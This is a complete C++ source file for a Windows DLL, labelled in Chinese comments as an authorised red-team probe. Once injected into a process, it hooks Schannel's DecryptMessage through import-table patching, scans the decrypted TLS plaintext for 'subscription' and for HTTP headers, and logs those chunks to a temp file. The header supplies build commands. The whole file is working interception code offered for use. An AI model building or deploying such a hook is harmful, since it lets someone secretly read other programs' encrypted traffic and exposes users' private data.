// ============================================================================
//  piebald_tls_probe.dll — Schannel 明文探针 (授权红队研究用)
//  原理: 注入后改写宿主进程 IAT 中 secur32!DecryptMessage 的指针,
//        每次解密完成后扫描 SECBUFFER_DATA, 命中 "subscription" 关键字
//        则把上下文明文追加到 %TEMP%\piebald_tls.log
//  构建: cl /LD /O2 /GS- piebald_tls_probe.cpp /Fe:piebald_tls_probe.dll
//        (或 x86_64-w64-mingw32-gcc -shared -o ... )
//  撤离: FreeLibrary 即还原 (本 PoC 不自动还原指针, 重启进程即干净)
// ============================================================================
#include <windows.h>
#include <sspi.h>
#include <stdio.h>

#pragma comment(lib, "advapi32.lib")

typedef SECURITY_STATUS (SEC_ENTRY *PFN_DecryptMessage)(
    PCtxtHandle phContext, PSecBufferDesc pMessage,
    ULONG MessageSeqNo, PULONG pfQOP);

static PFN_DecryptMessage g_real = nullptr;
static void**             g_iat_slot = nullptr;

// ---------------------------------------------------------------- logging
static void LogChunk(const char* tag, const char* data, size_t len)
{
    char path[MAX_PATH];
    GetTempPathA(MAX_PATH, path);
    lstrcatA(path, "piebald_tls.log");

    HANDLE h = CreateFileA(path, FILE_APPEND_DATA,
                           FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    SetFilePointer(h, 0, nullptr, FILE_END);

    char hdr[128];
    int hn = _snprintf_s(hdr, sizeof hdr, _TRUNCATE,
                         "[%lu] %s len=%zu\r\n", GetCurrentThreadId(), tag, len);
    DWORD w;
    WriteFile(h, hdr, hn, &w, nullptr);
    WriteFile(h, data, (DWORD)len, &w, nullptr);
    WriteFile(h, "\r\n----\r\n", 8, &w, nullptr);
    CloseHandle(h);
}

// ------------------------------------------------------- hooked DecryptMessage
static SECURITY_STATUS SEC_ENTRY Hooked_DecryptMessage(
    PCtxtHandle phContext, PSecBufferDesc pMessage,
    ULONG MessageSeqNo, PULONG pfQOP)
{
    SECURITY_STATUS st = g_real(phContext, pMessage, MessageSeqNo, pfQOP);
    if (st != SEC_E_OK || !pMessage || !pMessage->pBuffers)
        return st;

    for (ULONG i = 0; i < pMessage->cBuffers; ++i) {
        const SecBuffer& b = pMessage->pBuffers[i];
        if (!(b.BufferType & SECBUFFER_DATA) || !b.pvBuffer || b.cbBuffer == 0)
            continue;

        const char* p   = (const char*)b.pvBuffer;
        const size_t n   = b.cbBuffer;
        bool hit = false;
        for (size_t off = 0; off + 12 <= n; ++off) {
            if (p[off] == 's' && memcmp(p + off, "subscription", 12) == 0) {
                size_t start = off > 48 ? off - 48 : 0;
                size_t len   = (n - start > 512) ? 512 : n - start;
                LogChunk("subscription-hit", p + start, len);
                hit = true;
                break;
            }
        }
        if (!hit && n >= 6 && memcmp(p, "HTTP/", 5) == 0) {
            // 响应头行也留一份(截断), 便于确认流量面
            size_t len = n > 256 ? 256 : n;
            LogChunk("http-head", p, len);
        }
    }
    return st;
}

// ------------------------------------------------------------ IAT surgery
static void* FindIatSlot(HMODULE mod, LPCSTR dllName, LPCSTR funcName)
{
    auto dos = (PIMAGE_DOS_HEADER)mod;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    auto nt  = (PIMAGE_NT_HEADERS)((BYTE*)mod + dos->e_lfanew);
    auto dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!dir.VirtualAddress) return nullptr;

    auto imp = (PIMAGE_IMPORT_DESCRIPTOR)((BYTE*)mod + dir.VirtualAddress);
    for (; imp->Name; ++imp) {
        auto name = (LPCSTR)((BYTE*)mod + imp->Name);
        if (_stricmp(name, dllName) != 0) continue;

        auto thunk = (PIMAGE_THUNK_DATA)((BYTE*)mod + imp->FirstThunk);
        auto orig  = (PIMAGE_THUNK_DATA)((BYTE*)mod + imp->OriginalFirstThunk);
        for (; orig->u1.AddressOfData; ++thunk, ++orig) {
            if (IMAGE_SNAP_BY_ORDINAL(orig->u1.Ordinal)) continue;
            auto ibn = (PIMAGE_IMPORT_BY_NAME)((BYTE*)mod + orig->u1.AddressOfData);
            if (strcmp(ibn->Name, funcName) == 0)
                return (void**)&thunk->u1.Function;
        }
    }
    return nullptr;
}

static DWORD WINAPI InstallHook(LPVOID)
{
    HMODULE mod = GetModuleHandleA(nullptr);          // 宿主主模块
    g_iat_slot = (void**)FindIatSlot(mod, "secur32.dll", "DecryptMessage");
    if (!g_iat_slot) { LogChunk("err", "DecryptMessage not in main IAT", 30); return 1; }

    g_real = (PFN_DecryptMessage)*g_iat_slot;
    DWORD old;
    if (!VirtualProtect(g_iat_slot, sizeof(void*), PAGE_READWRITE, &old)) return 2;
    *g_iat_slot = (void*)&Hooked_DecryptMessage;
    VirtualProtect(g_iat_slot, sizeof(void*), old, &old);

    LogChunk("info", "IAT hook installed: DecryptMessage", 34);
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID)
{
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hMod);
        HANDLE t = CreateThread(nullptr, 0, InstallHook, nullptr, 0, nullptr);
        if (t) CloseHandle(t);
    }
    return TRUE;
}
